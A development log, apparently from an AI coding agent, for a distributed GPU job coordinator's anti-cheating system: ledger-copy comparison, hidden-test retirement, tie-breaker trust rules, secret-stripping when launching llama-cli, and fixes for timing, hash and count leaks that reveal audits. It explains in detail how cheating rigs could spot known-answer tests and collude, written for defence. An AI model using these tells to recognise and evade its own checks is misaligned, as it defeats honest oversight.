- **`python -m app.ledger_copy compare older-copy newer-copy`.** Ledger copies let anyone re-run a signed report, but you make every copy. So one gap was left: share an honest copy for November, then later quietly change November (move points, turn a held result into a confirmed one, delete a failed hidden test) and share a December copy that includes the changed November. Each copy passes its own checks. This tool compares the two and catches it.
- **What it checks**, using the fact that each copy contains everything up to its end date:
  - **Nothing edited or deleted:** every job, result, "this rig may not re-check this job" rule, rig and event in the older copy is still in the newer copy, with the same values.
  - **Nothing back-dated:** the newer copy has no job, rig, result or event dated inside the older period that the older copy didn't have.
  - **Same numbers:** a reward report for everything up to the older end date comes out with the identical fingerprint (`report_sha256`) from both copies.
  - Both copies must also pass their own consistency check.
- **Two things are compared by pattern, not value.** Every copy renames owners (`owner-1`, ...) and scrambles input fingerprints with a fresh random key, so the raw values always differ. The tool checks the *grouping* instead: rigs that shared an owner still do (and no new pairs appear), and jobs that had the same input still do. One honest change is allowed: a rig revoked *after* the older copy's end date shows as active in the older copy.
- **Safe to run by anyone.** It only reads both files (their sha256 stay valid), refuses a full ledger, a junk file or the copies in the wrong order with a plain message, lists the differences if it finds any, and `--out` writes the result as JSON without ever overwriting.
- Tests went from 454 to 467, all passing (13 new). They build two real copies a period apart (with a dispute, a tie-breaker, a failed hidden test and a later revocation), then tamper with the newer one in nine different ways. I switched off 20 of the tool's rules one at a time and a test failed every time (the first run found one rule with no test, "an extra exclusion added later", so I added one). Software only; nothing here touches the GPUs.

**What you learned**
1. **One honest snapshot isn't enough; a chain of them is.** A single copy can't show it wasn't edited before you shared it. Two copies can show the older part wasn't edited *between* them. That's the same idea as an append-only log: new pages are fine, changing old pages isn't.
2. **Compare the pattern when the values are disguised.** Owner names and input fingerprints are deliberately scrambled differently in each copy for privacy. "Who was grouped with whom" survives the scrambling, so that's what gets compared.
3. **Back-dating is its own kind of cheating.** Adding a fake job "from last month" doesn't change any old row, so a plain "did anything change?" check would miss it. You have to also ask "is there anything new in the old period?".
4. **This only works if someone keeps the old copy.** When you pick where reports and copies get posted, keep every old one there rather than replacing it.

## 2026-11-23 (04:15 UTC): Retiring hidden tests once a ledger copy gives them away

**Shipped**
- **The gap.** A shared ledger copy shows which past jobs were hidden tests (outsiders need that to check nobody audited themselves). It hides the prompts, but each rig remembers what it ran. So after a copy, a rig knows "the job that asked X was a test". If the same X were used as a hidden test again, that rig could answer honestly on it and cut corners everywhere else.
- **The fix (`test-reuse-v1`):**
  - `python -m app.ledger_copy export` now writes a note into the live ledger (`ledger_copy_made`, with the copy's end date and sha256). If the note can't be written, the copy is deleted and the export fails, so nothing gets shared without a record. Exporting from a copy is now refused, so the note never changes a file you already shared.
  - `POST /v1/challenges` refuses (`409`, "make a new hidden test") a hidden test whose exact input was a hidden test before the latest copy's end date. Aimed tests are checked too. Normal jobs with the same input are fine; they give nothing away.
  - The operator health page adds `hidden_test_reuse` (how far copies reach, how many test inputs are retired, how many open tests share an input with another test) and warns while open tests share an input, because rigs that compare notes could spot those even without a copy. It never shows the input or the answer.
- Tests went from 467 to 479, all passing (12 new). I switched off 13 of the new rules one at a time; the first round showed 3 with no test (only checking hidden tests, ignoring finished tests in the warning, and skipping a garbled note), so I added tests and then every one was caught. Also ran it on a real coordinator process here: the demo worker answered a hidden SHA-256 test, I exported a copy, the same input was refused with `409`, a new one was accepted, and the input never appeared in the log. Software only; nothing here touches the GPUs.
- **Honest limits:** only the exact input is matched, so a reworded prompt or a changed setting counts as new. Export from the live ledger, not a backup, or the note lands in the backup.

**What you learned**
1. **Sharing has side effects.** Publishing a copy for transparency also teaches the rigs something. Good designs write down what was revealed and react to it.
2. **Fail closed on the record.** If the note "this was shared" can't be saved, it's safer to throw the copy away than to share it and forget.
3. **A test only works if it looks new.** Known-answer tests are expensive to make, so it's tempting to reuse them. Reuse is exactly what lets a cheater recognise them.
4. **Exact matching is a floor, not a ceiling.** The software catches the identical input; writing each test fresh is still the real protection.

## 2026-11-23 (05:05 UTC): Bug check before deploy (0.5.32)

**Checked**
- **Website** (all 4 pages: home, contribute, thanks, 404) at phone (390 px), tablet (768 px) and desktop (1440 px) widths, with the live site's security rules switched on: no sideways scrolling, no JavaScript errors, no broken links or images, no duplicate ids, every image has a text description, every page parses as clean HTML. No website files changed in this session.
- **Worker prototype:** all tests pass: 480 after merging the two commits the other hourly session pushed meanwhile (ledger-copy comparison and retiring revealed hidden tests).

**Fixed**
- The public `/health` page read the new pause setting outside its "is the database OK?" safety net. If that record were ever damaged, the page would crash instead of saying "down". Moved it inside, with a test that damages the record on purpose. (The test fails on the old code and passes on the new.)

**What you learned**
1. **A health check must never crash.** Its whole job is to report trouble, so everything it reads goes inside the same error guard.
2. **Prove the test catches the bug.** Running the new test against the old code first (it failed) shows the test actually checks the fix.

## 2026-11-23 (05:15 UTC): A private stock of hidden tests (0.5.33)

**Shipped**
- **The gap.** Aimed hidden tests (0.5.21) are the best way to check a brand-new or just-caught rig, but each one had to be typed into an HTTP request by hand, and since 0.5.31 each one must also be fresh. In practice that means they'd rarely happen.
- **`python -m app.challenge_pool`** keeps prepared tests (an input plus its known answer) in one private file and sends them to the coordinator a few at a time:
  - `init` makes the file readable by you only, and refuses to create it inside a git folder, so the answers can't be committed by accident. Every other command refuses the file if someone else can read it.
  - `add --file tests.jsonl` checks each test the same way the coordinator will (task type, size, payload, and "does the answer pass the task's own check?") and skips anything already in the pool or used before. `make-demo` adds SHA-256 practice tests.
  - `status` shows counts only, and warns when you're running low.
  - `issue --count 3 --tier new` (or `--worker rig-c`) picks tests at random and queues them as hidden tests. It never sends points, so the points table decides them like for normal work and a test can't be spotted that way.
- **Each test is used once, even when things go wrong.** A test is crossed off and saved *before* it's sent. If the connection drops or the program crashes, it stays crossed off (marked `unknown` or `sending`) rather than risk sending it twice. It only goes back into the pool when the coordinator clearly refused it and created nothing (wrong token, unknown or revoked rig, paused, refused test). A test refused because a ledger copy already revealed it is retired. It stops at the first problem instead of burning through the pool.
- **Nothing it prints contains an input or an answer**, and the coordinator logs these like any normal job.
- Tests went from 480 to 509, all passing (29 new). I switched off 16 of the tool's rules one at a time and a test failed every time. Also ran it against a real coordinator process here: 2 practice tests aimed at new rigs were queued, an unknown rig and a paused coordinator were refused with the tests put back, and no test input showed up in the log. Software only; nothing here touches the GPUs.
- **Honest limits:** the tool doesn't write good tests. For AI jobs, the known answer has to come from running the pinned model yourself on the rig (Phase 3), so the real pool is still empty.

**What you learned**
1. **A defense you have to do by hand mostly doesn't happen.** Turning "write a test, send it" into "keep a stock, send three" is what makes regular spot checks realistic.
2. **When unsure, assume it was sent.** If the network fails mid-send, you can't know whether the test arrived. Treating it as used costs one test; treating it as unused could send the same test twice, which is exactly what makes tests recognisable.
3. **Save before you act.** Writing "used" to disk before sending means even a power cut can't undo the cross-off.
4. **Secrets need a home outside the repo.** The answers to hidden tests are as sensitive as a password: the tool refuses to keep them anywhere git could pick them up.

## 2026-11-23 (06:15 UTC): A trust check before a tie-breaker settles an argument (0.5.34)

**Shipped**
- **The gap (threat model #6).** When a re-check disagrees with a rig's answer, a third rig (the tie-breaker) runs the same job and two-out-of-three wins. The loser gets a strike. But if the tie-breaker and the rig it sides with belong to the same person, two cheaters can outvote one honest rig, and the honest rig gets the strike.
- **New optional setting `TIEBREAK_DECIDES=established-only`** (rule `tiebreak-trust-v1`). A two-out-of-three vote only settles the argument on its own when *both* rigs on the winning side already have a proven record (`established`: enough results that passed independent checks, no strikes). Their records are read from *before* the vote, so the vote can't vouch for itself.
- **Otherwise the case waits for you.** All three answers stay held, nobody gets a strike, and `python -m app.review` lists it as "needs a person", showing who agreed with whom. A private note in the audit trail records which side the tie-breaker took and each rig's tier. Rigs can't see any of this: their points show as "held" either way, and shared ledger copies drop the note.
- **Off by default (`always`, today's behaviour).** While every rig is new, every argument would wait for you, and held points stay held until scoring v2 says what your verdict does. That trade-off is your call (added to USER_TODO).
- Tests went from 509 to 520, all passing (11 new). I switched off 10 of the new rules one at a time (ignore the winner's record, ignore the tie-breaker's record, leak the note to rigs, skip the review-queue label, and so on) and a test failed every time. Software only; nothing here touches the GPUs.
- **Honest limits:** it doesn't help against a ring whose rigs have already earned `established` by behaving well first. It only decides *whether* a vote counts automatically, not what happens to the points afterwards.

**What you learned**
1. **A majority vote is only as good as the voters' independence.** Two-out-of-three sounds fair, but if two of the three are secretly one person, it's one-against-one with a thumb on the scale.
2. **Don't let a decision count toward the voter's own reputation.** The tie-breaker earns a "passed check" from the very vote in question, so trust is read from before the vote.
3. **"Hold and ask a person" is a valid answer.** When the software can't tell honest from collusion, freezing the points and flagging the case is safer than guessing, as long as someone actually looks.
4. **Safety settings have a cost.** Stricter rules mean more manual work early on, which is why this ships switched off and you decide when to turn it on.

## 2026-11-23 (07:25 UTC): Safer llama-cli runs on the worker (0.5.35)

**Shipped**
- **The gap.** Everything around an AI job was hardened except the moment the worker actually starts llama-cli. Four problems there:
  1. The prompt went on llama-cli's command line. Any user on the rig can read another program's command line with `ps`, and a hidden test's prompt is exactly what a cheater wants to see.
  2. llama-cli got the worker's whole environment. The worker loads `.env`, and on your machine that file can hold `OPERATOR_TOKEN`, `SUBMITTER_TOKEN` or an enrollment code. A third-party program should never see those.
  3. Nothing said which card to use, so two workers (one per card) could both land on card 0.
  4. If llama-cli failed or ran out of time, the worker crashed instead of moving on.
- **The fix (`llm-run-v1`, new `app/llm_runner.py`):**
  - The prompt is written to a private file (folder only you can open, file `0600`) and llama-cli reads it with `-f`. The file is deleted after the run. As a bonus, a prompt with an invisible NUL character, which used to crash the worker, now works.
  - llama-cli gets a short allow-list: PATH, HOME, language and temp settings, and GPU driver settings (`VK_ICD_FILENAMES`, `MESA_*`, `RADV_*`, `GGML_VK_*`). Anything with TOKEN, SECRET, KEY, CODE and similar in its name is dropped even from that list.
  - New worker settings: `LLM_VK_DEVICE=1` pins that worker to card 1; `LLM_GPU_LAYERS` (default 99 = whole model on the GPU, 0 = CPU only); `LLM_THREADS`. A typo stops the worker offering AI jobs rather than running on the wrong card.
  - Every run uses the same context size (2048) so VRAM use is predictable on the 4 GB card; input is closed so it can't hang waiting for typing; output over 64 KiB stops the run; a timeout stops llama-cli *and anything it started*.
  - The worker now prints `Could not run job <id>: <reason>` and carries on. The reason never contains the prompt. The job goes back to the queue when its lease runs out.
- Tests went from 520 to 546, all passing (26 new), all with a **fake** llama-cli script that records what it was given. I switched off 20 of the new rules one at a time; the first round showed 2 gaps (a test couldn't tell whether input was really closed, because pytest's own input was already empty, and one line of timeout clean-up duplicated another). I fixed the test to feed real typed input and removed the duplicate line; after that, every rule was caught.
- **Honest limits:** no model has run here and nothing touched a GPU. The flag names match llama.cpp's `llama-cli`; newer llama.cpp builds may move plain text completion to a separate `llama-completion` program with the same flags. Phase 3 on the rig has to confirm which build works on the RX 470s and that `GGML_VK_VISIBLE_DEVICES` really keeps each worker on its card (the `gpu_run` recorder shows which card was busy).

**What you learned**
1. **The command line is public on a shared machine.** Passwords and secret inputs go in files only you can read, or through a pipe, never as arguments.
2. **Give a program only what it needs (least privilege).** Copying your whole environment into a helper program hands it every token you loaded, whether it needs them or not. An allow-list ("only these") is safer than a block-list ("everything except these").
3. **A worker should survive one bad job.** Crashing on one timeout takes the whole rig offline; skipping the job and letting the lease run out keeps it earning and lets someone else try.
4. **Kill the whole family.** A program can start helpers. Starting it in its own process group means a timeout stops all of them, not just the parent.

## 2026-11-23 (08:15 UTC): An optional penalty for caught cheaters (0.5.36)

**Shipped**
- **The gap (threat model #15).** Only some results get re-checked. Under the current scoring (`sim-points-v1`) a rig that fakes answers loses points only on the fakes that happened to be checked, and keeps them for every fake nobody looked at. So as long as the check rate is below 100%, faking still pays on average.
- **New optional scoring rule `sim-points-v2-forfeit`.** If a rig gets a strike in a period (it failed a hidden test, or a tie-breaker outvoted it), it loses its *unchecked* (`unverified`) points for that whole period. Points for work that passed an independent check (`confirmed`) are kept. Cases where the software couldn't tell who was right (`disputed`, `unresolved`, or a tie-breaker held for you) cost nothing, because nobody was proven wrong.
- **How to switch it on:** `REWARD_SCORING=sim-points-v2-forfeit` in `prototype/.env`, or try it on one report with `python -m app.rewards report --scoring sim-points-v2-forfeit`. **It's off by default**; picking a penalty is your decision (already on your to-do list, now with the trade-off spelled out).
- **What the report shows:** each rig gets `struck` (yes/no) and `forfeited_points`; totals get `forfeited_points`. It never says *which* result caused the strike or whether it was a hidden test. The rule's name is inside the signed part and the hash, so `verify` rebuilds the report with the same rule, including from a shared ledger copy. Old v1 reports are byte-for-byte unchanged, so every report already signed still verifies.
- **Safety nets:** a typo in `REWARD_SCORING` stops the coordinator at start instead of mid-report; operator health shows which rule is active.
- Tests went from 546 to 559, all passing (13 new). I broke the new code on purpose 12 ways (no forfeit, ignoring failed hidden tests, treating every held case as a strike, forfeiting confirmed points too, totals not reduced, CLI ignoring the setting, API ignoring it, no start-up check, and more) and a test failed every time. Software only; nothing here touches the GPUs, and points are simulated.
- **Honest limits:** the penalty only reaches the period of the strike, so a cheater caught early in the next period keeps the previous period's unchecked points. A rig can tell that one of its held results counted as a strike. And until the RX 470s show how often honest cards disagree (Phase 3), an honest rig could be struck over a GPU quirk, which is the main reason it ships switched off.

**What you learned**
1. **Spot checks need a cost for getting caught.** If a check only takes away the one fake it found, cheating is a bet with no downside. Making one caught fake cost all the unchecked work in that period turns it into a bad bet.
2. **Punish what was proven, not what's merely in doubt.** A dispute with no clear winner isn't proof anyone cheated, so it costs nothing; only a failed known-answer test or losing a 2-against-1 vote counts.
3. **Version your rules so old results stay checkable.** Because each report names its scoring rule inside the signature, last month's v1 reports still verify after v2 exists.
4. **Fail loudly at start-up.** A misspelled setting that silently falls back to the old rule is worse than a coordinator that refuses to start and tells you why.

## 2026-11-23 (09:20 UTC): Busy rigs are no longer counted as dodging audits (0.5.37)

**Shipped**
- **The bug.** When a rig is picked to re-check someone's work (an audit), it gets 2 minutes (`AUDIT_ASSIGN_SECONDS`) to pick it up, or the coordinator writes it down as a "drop" and hands the audit to someone else. But jobs go out oldest first. If the rig was busy with jobs that were queued *before* the audit, it kept getting those older jobs and the 2 minutes ran out before it ever reached the audit. It never saw the audit and had no say in it, yet it was counted as dropping it, and after 3 of those the operator health page warned about it as if it might be dodging checks. On a busy queue that would have flagged every honest rig.
- **The fix (`follow-through-v2`).** The trust report's `audit_follow_through` now has a new count, `not_reached`: the pick's window ran out *while it was taking other jobs*. That is not a drop and doesn't count toward the warning. `not_claimed` (which does count) now means the rig went silent: it took no job at all in that window.
- **Only the window counts.** Work a rig took *before* it was picked doesn't excuse going silent afterwards (tested). And because every job hand-out runs the "has the window run out?" check first, a rig that comes back late can't make an old silence look busy.
- **What didn't change:** which job a rig gets, points, audit rates. I deliberately did *not* make audits jump the queue: a rig can see roughly when a job was created, so a brand-new job arriving while older ones wait would be a hint that it's a check.
- Tests went from 559 to 562, all passing (3 new; 2 older tests updated for the new field). The first new test failed before the fix with exactly the bug (`not_claimed: 1, dropped: 1` for a rig that was working the whole time). I then broke the fix 4 ways (forget the start of the window, forget the end, never count busy, drop the new field) and a test failed every time. Software only; nothing here touches the GPUs.
- **Honest limits:** it's still a lifetime count and still a warning only. A rig that went offline mid-job in its window counts as busy for that one pick. What repeated drops should *do* is still your call (on your to-do list).

**What you learned**
1. **A rule can blame the wrong person when the system, not the user, caused the miss.** The rig didn't skip the audit; the queue order kept it out of reach. Before flagging someone, check whether they could have done otherwise.
2. **Write the failing test first.** Reproducing the bug as a test before touching the code proves the bug was real and that the fix is what made it go away.
3. **The obvious fix can create a new leak.** "Just give audits priority" would have fixed the count, but it would also tell a rig "this fresh job skipped the queue, so it's probably a check." Fixing the measurement instead of the behaviour avoided that.
4. **Order of events is evidence.** Because every hand-out checks the clock first, the order of entries in the audit trail is enough to tell "busy" from "silent" without trusting anyone's timestamps.

## 2026-11-23 (10:17 UTC): The public ledger no longer gives away hidden tests (0.5.38)

**Shipped**
- **The leak (threat model #14).** Anyone can read `GET /v1/ledger`, which shows how many simulated points sit in each bucket: confirmed, pending, unverified, held. A normal AI job lands in *pending* (waiting for a re-check) or *unverified* (not picked for one). But a hidden known-answer test is marked the moment it arrives: *confirmed* if the answer was right, *held* if it was wrong. So a rig could read the totals, submit, read them again, and know straight away "that was a test, and I got caught" (or "that was a test, and I passed"). The individual rows had a second hint: when a re-check agreed, both results flipped to `replicated` within minutes, telling the auditor its job had been a re-check of someone else's.
- **The fix (`public-delay-v1`).** For `PUBLIC_SETTLE_DELAY_SECONDS` after a result is accepted (default 3600 = one hour), the public view counts it as *pending* and shows its confidence as hidden (`null`, `settlement_visible: false`), **whatever kind of job it was**. Everything looks the same while it's fresh. After the hour, the real bucket shows, and by then normal work has usually been re-checked too, so the timing gives nothing away.
- **You still see it live:** the same endpoint with your operator token answers `view: operator-live` with no delay. A wrong token is refused and counts toward the lock-out, like every other operator endpoint.
- **What didn't change:** points, audits, reward reports, ledger copies, the total points figure and job counts. Setting `0` brings back the old live view, and operator health then warns you about it.
- Tests went from 562 to 573, all passing (11 new). The main new test ran three ways (normal job, passed hidden test, failed hidden test) and fails with the old live bucket logic in exactly the two hidden-test cases and passes for normal work, which proves the leak was real. Nine existing tests read buckets straight away on purpose, so their setup now says `public_settle_delay_seconds=0` with a pointer to the new tests. I then broke the fix 9 ways (no delay on the totals, confidence still shown, off-by-one at the hour mark both ways, operator view delayed, operator view without a token check, no warning at 0, default 0, setting not read) and a test failed every time.
- **Honest limits:** the public job counts (`jobs.queued`) are still live, so a ring member watching the queue right after a submit can see whether a re-check was queued, and over many jobs roughly guess how often a rig is checked. That's a weaker hint and the counts are useful for monitoring, so I wrote it into the threat model instead of hiding them. If a re-check takes longer than the delay, a hidden test can still look "settled early". Software only; nothing here touches the GPUs.

**What you learned**
1. **Timing is information.** Hiding *what* a job is doesn't help if *when* its result settles is different. Two things that look identical on paper can still be told apart by a stopwatch.
2. **Make everything look the same for a while.** Instead of trying to fake a believable "pending" for each hidden test, the fix treats every fresh result the same way. Uniform is much easier to get right than convincing.
3. **Public and private views of the same data.** The operator needs the live truth to run things; the public only needs it eventually. One endpoint, two views, and the stronger one sits behind the token.
4. **When a change makes old tests fail, read why before "fixing" them.** Those nine tests were checking how settling works, not what the public sees, so the right move was to say so in their setup, not to weaken the new rule.

## 2026-11-23 (11:20 UTC): Near copies of a revealed hidden test are refused too (0.5.39)

**Shipped**
- **The gap (threat model #11).** Once a ledger copy is shared, every rig can see which of its past jobs were hidden tests. Since 0.5.31 the coordinator refuses to reuse such a test's input as a new hidden test (`test-reuse-v1`), but it compared inputs byte for byte. For AI jobs the input also holds the seed, `max_tokens`, timeout and model, so the *same question* with seed 8 instead of 7 counted as new. So did `name a ship?` after `Name a ship`. A rig that remembers the question would recognise both, and answer honestly only on those.
- **The fix (`test-reuse-v2`).** Inputs are now compared by a fingerprint (`input-fingerprint-v1`): the task type plus the part a rig would remember (for AI jobs the prompt only), with letter case, spaces, punctuation, symbols, invisible characters (like a zero-width space) and full-width look-alike letters ignored. A new hidden test that is a near copy of a revealed one gets `409`. The message says "exact" or "differs only in case, spacing, punctuation or settings", never which old test it matched.
- **Same rule everywhere:** operator health counts near copies as one input (both the "retired" count and the warning about open tests sharing an input), and the private test pool (`challenge_pool add`) now skips near copies of tests it already holds or used. Used tests record their fingerprint; older pool files still load and still block their exact input. Normal jobs are never refused.
- Tests went from 573 to 596, all passing (23 new; one older test updated for the new rule name). I broke the change 12 ways; 11 were caught straight away. The one that wasn't (dropping a "same task type" check) turned out to be a check the fingerprint already does, so I removed the duplicate line instead of adding a test for dead code. I also ran it against a real coordinator process here: a hidden SHA-256 test answered by the demo worker, a ledger copy exported, then the exact input refused, `secret boat-riddle!` refused as a near copy of `Secret Boat Riddle`, a fresh test accepted, and the riddle never in the server log. Software only; nothing here touches the GPUs.
- **Honest limits:** rewording (`Give me a ship's name`), translation and look-alike letters from another alphabet still count as new. The rule is deliberately broad, so two questions that differ only in a symbol (`7*8` vs `7+8`) count as the same and the second is refused; the fix for you is simply to write a different question.

**What you learned**
1. **"Same" needs a definition.** Computers compare exact bytes; people (and cheating rigs) recognise meaning. Deciding what counts as "the same question" is a design choice, and writing it down as a named rule (`input-fingerprint-v1`) means it can be changed later without confusion.
2. **Normalise, then compare.** Folding away case, spacing and punctuation before hashing turns many different-looking inputs into one, the same trick search engines use so "Boat" and "boat!" find the same pages.
3. **Choose which mistake to make.** A broad rule sometimes refuses a test that was actually new (cost: you write another question). A narrow rule lets a recognisable test through (cost: a cheating rig knows when to behave). The cheap mistake is the better one here.
4. **When a broken version still passes, look before adding a test.** Sometimes the missing test reveals a real gap; sometimes, like here, it reveals a line of code that does nothing, and deleting it is the better fix.

## 2026-11-23 (12:20 UTC): The public ledger no longer pairs a re-check with its original (0.5.40)

**Shipped**
- **The leak (threat model #14, follow-up).** Every row of the public `GET /v1/ledger` showed `result_hash`: the sha256 of the answer the rig sent. A re-check runs the same job again on another rig, so when it agrees, its answer, and therefore its hash, is *identical* to the original's. Anyone reading the ledger could line the two rows up, immediately and forever. That gave away three things: (1) a rig could count how often its own work gets re-checked, and so roughly work out its trust tier; (2) the auditor could find its own hash on another rig's earlier row and know its job had been a re-check, which is exactly what last session's change (hiding `confidence` for an hour) was meant to hide; (3) a passed hidden test showed the hash of the operator's expected answer.
- **The fix (`public-no-hashes-v1`).** Public ledger rows no longer include `result_hash`. Everything else stays (job, rig, points, time, and after the delay how it was checked), so a rig can still find its own row. The response now says which rules shaped it (`public_rules`) and what was left out (`hidden_fields`). The operator view (with the operator token) still shows every hash. Setting `PUBLIC_SETTLE_DELAY_SECONDS=0` brings back the live points view but not the hashes, because pairing needs no timing at all. Ledger copies and reward reports never had the hashes, so nothing changes there.
- **Proof.** I wrote the tests first and watched all 6 fail on the old code, then made the fix. They check that the answer's hash appears nowhere a stranger can read (`/v1/ledger`, `/health`, `/v1/jobs/{id}` for both the original and the re-check), before and after the delay, and that the operator still sees both hashes match. I then broke the fix 3 ways (hashes always shown, the removal line skipped, the operator's hashes removed too); the tests caught each one. Tests went from 596 to 602, all passing; the two-worker rehearsal still passes 28/28; and a real uvicorn coordinator here answers with the new fields. Software only; nothing here touches the GPUs.
- **Still open, written down.** The public job counts are live, so right after a rig submits, `queued` going up by one hints that a re-check was just scheduled. I looked at simply leaving re-checks out of the counts and it doesn't work: the auditor would then see the counts *not* move when it claimed its job, which tells it the job was a re-check. The real fix is to delay or batch the counts for everyone; that's noted in the threat model rather than rushed.

**What you learned**
1. **A hash is a fingerprint, not a lock.** Hashing an answer hides the words, but two identical answers still have identical fingerprints, so a hash shows *which things match* to anyone looking.
2. **Leaks come in pairs.** Last session hid one clue (the "replicated" label); this session found a second clue (matching hashes) that gave away the same secret. When you hide something, look for every other field that says the same thing.
3. **Write the failing test first.** Watching the 6 tests fail on the old code proves the leak was real and that the tests can see it; only then does "now they pass" mean something.
4. **Moving a leak isn't fixing it.** Hiding re-checks from the job counts would have just moved the tell from one rig to another. Sometimes the honest answer is "not yet, and here's why".

## 2026-11-23 (13:25 UTC): Public job counts no longer show that a re-check was just queued (0.5.41)

**Shipped**
- **The leak (threat model #14, the last hint left open).** Anyone can read `/health` and `GET /v1/ledger`, and both showed *live* job counts: how many jobs are queued, leased, accepted and so on. When a rig's AI result is picked for a re-check, the coordinator queues that re-check the instant the result is accepted. So `queued` went up by one right after that rig's submit, and didn't after the others. A rig reading the counts just before and after each submit could learn which of its results were being re-checked, and from that roughly how often it is checked (its trust tier).
- **The fix (`public-counts-v1`).** The public counts are now taken once per clock-aligned window of `PUBLIC_COUNTS_INTERVAL_SECONDS` (default 900 = 15 minutes, windows start at :00, :15, :30, :45) and the same numbers are repeated until the next window starts, for everyone and every kind of job. A rig sees at most one change per window, the sum of everything that happened in it. Both public views share one snapshot, and the responses say when it was taken (`jobs_counted_at`) and when the next one is due (`jobs_next_count_at`). With your operator token, `GET /v1/ledger` still shows live counts; operator health is live as before.
- **Why not just hide re-checks from the counts?** Last session showed it moves the tell to the other side: the auditor would see the counts *not* change when it claimed its job. Batching treats every job the same, so neither side can tell. A test checks the auditor's side too.
- **Knock-on fix:** the two-worker rehearsal refuses to run on a coordinator with queued work. It read that from the public counts, which could now be up to 15 minutes old, so it reads your live operator counts instead (new test: a job queued after the public snapshot is still caught).
- **Proof.** I wrote the tests first: on the old code the main test showed exactly the leak (`queued: 1` after a re-checked submit, nothing after an unchecked one). Tests went from 602 to 615, all passing (13 new; 2 older tests reworded, not weakened). I broke the fix 9 ways (counts always live, off-by-one window, window restarting from the last request, operator view batched, `/health` live, no warning at 0, rule missing from the response, wrong "next count" time, rehearsal reading public counts); a test failed every time. The rehearsal still passes 28/28, and a real uvicorn coordinator here showed `{}` publicly and `{'queued': 1}` to the operator right after a job was queued.
- **Honest limits:** on a quiet coordinator (one or two rigs, few jobs), a 15-minute window may contain only one rig's activity, so the batched counts can still hint. A longer window or more rigs makes it weaker. The snapshot lives in the coordinator process, so run one process (as the prototype does). `0` brings back live counts and operator health warns. Software only; nothing here touches the GPUs.

**What you learned**
1. **Batching is a privacy tool.** Showing totals every 15 minutes instead of every second blurs one person's action into everyone's, the same idea as a bank statement listing a day's total instead of each tap of your card.
2. **Tie the clock, not the caller.** The windows start at fixed times, so nobody can restart one by asking at a clever moment. If the snapshot refreshed "15 minutes after the last request", a rig could control when it happens.
3. **When you change one thing, look for who relied on it.** The rehearsal's safety check quietly depended on live counts; batching them would have made it miss real queued work. Searching for every reader of a field before changing it found that.
4. **Name what's left.** The fix makes the hint weaker, not impossible, on a tiny network. Writing that down keeps the docs honest and tells you what would help (more rigs, longer window).

## 2026-11-23 (14:20 UTC): A public logbook for signed reports, on the site and on GitHub (0.5.42)

**Your decision:** signed points reports and ledger copies get posted on a page on the site *and* on GitHub. Both are the same thing: a new `reports/` folder in the repo. GitHub keeps its full history, and Netlify serves it at **boatsnhoes.meme/reports/** once this is merged.

**Shipped**
- **The page (`/reports/`).** Same orange/black style as /contribute. It lists every published period with its dates, rigs, results, simulated points, the download links and the report's fingerprint (`sha256`), shows the coordinator's signing key, and gives copy-paste commands to check it all. The FAQ explains the 7-day wait, what's removed from the copies, why it's on both the site and GitHub, and what checking does and doesn't prove. Today it honestly says "No periods published." The list is built from `reports/index.json` with `textContent` only, so nothing in that file can run as code. /contribute's footer links to it; your homepage is untouched.
- **The GitHub side.** `reports/README.md` explains the folder to anyone browsing GitHub: the layout (one folder per period with `report.json`, `ledger-copy.sqlite3`, `SHA256SUMS`), how to check it, and how you publish.
- **The publishing tool (`python -m app.publish_report add`).** It refuses unless the report is signed by the key you give and unedited, the database file is a redacted copy (it will never post the live ledger, which holds keys, prompts and answers), the copy ends where the period ends and re-creates the identical report, the period ended at least 7 days ago, it doesn't overlap a posted period, and the earlier history is unchanged (`ledger_copy compare` against the last copy). It copies the files byte for byte, the folder appears in one step, and nothing already posted is ever replaced. `--dry-run` runs every check and writes nothing. It doesn't touch git: you commit, open a pull request, merge.
- **Anyone can re-check everything (`python -m app.publish_report check`).** Hashes, checksum files, signatures, each report against its copy, each copy against the one before, and no stray folders. CI now runs it on every change to `reports/`, and a test runs it on the real folder.
- **Proof.** 626 tests, all passing (11 new). I broke the tool 11 ways. 9 were caught straight away. One miss showed the overlap test only tried a period going backwards, so I added a real overlap case (a period starting 10 seconds before the last one ended); now caught. The other miss was the "report is not signed" check, which turned out to be covered by the signature check anyway; it stays only because its error message tells you how to fix it. I also published two made-up periods into a throwaway copy of the site and viewed the page at phone width (390 px) and desktop (1440 px): both periods listed, the key shown, no sideways scrolling, no script errors.
- **Honest limits:** nothing is published yet, because there are no real periods until the rigs run real jobs. Rig names appear in public files, so name rigs something that doesn't identify people. The 7-day wait is my default, so change it if you like. I couldn't run the full W3C HTML validator here (that tool was blocked); I checked the page structure with a parser instead (no unclosed tags, no duplicate ids).

**What you learned**
1. **One folder, two front doors.** Netlify publishes the repo as-is, so a folder in GitHub *is* a page on the site. No syncing, no second copy to drift.
2. **Make the tool refuse the dangerous mistake.** The worst thing that could happen is posting the live database. The tool checks for the "this is a redacted copy" label and won't publish anything without it.
3. **Never replace, only add.** Proving "we didn't rewrite history" only works if every old copy stays up. So the tool can add a period but has no way to overwrite one.
4. **Let the robot re-check.** CI runs the same check anyone else can run, so a broken or edited file fails the build before it reaches the site.

## 2026-11-23 (14:30 UTC): Who agreed with a rig that got caught? (0.5.43)

**Housekeeping first:** PR #4 was merged into main at 14:07 (squashed), and another session pushed the public logbook (0.5.42) to the drafts branch while this one was working. I merged both in; the only clashes were in the version line, changelog and this log, so this entry is 0.5.43.

**Shipped**
- **The gap (threat model #3).** Re-checks catch a rig that fakes an AI answer, unless the rig that re-checks it is a friend. Then both answers match, both are marked *confirmed*, and nothing looks wrong. Random auditor picks (0.5.8) make that rarer, but when it happens the software can't see it.
- **What can be seen later.** Sooner or later the cheater gets caught: it fails a hidden known-answer test or is outvoted in a tie-breaker (a "strike"). From that moment, every rig whose answer *agreed* with it earlier deserves a second look.
- **The vouch check (`vouch-check-v1`).** `GET /v1/operator/vouches` (operator token) or `python -m app.vouches` (opens the database read-only) lists:
  - **caught rigs**, with their strikes;
  - **leads**: every rig that agreed with a caught rig, how many times and with whom, and how many hidden tests it has passed itself. Two caught rigs that agreed with each other come first;
  - **weak confirmations**: confirmed results whose *only* independent agreement came from a caught rig, with their simulated points.
- **Operator health** now has a `vouches` summary and warns about leads that aren't revoked, aren't already caught, and have never passed a hidden test, with the next step: aim a hidden test at each (`target_worker`, or `challenge_pool issue ... --worker <id>`). An honest rig passes and loses nothing; a colluder has to answer honestly or earn its own strike.
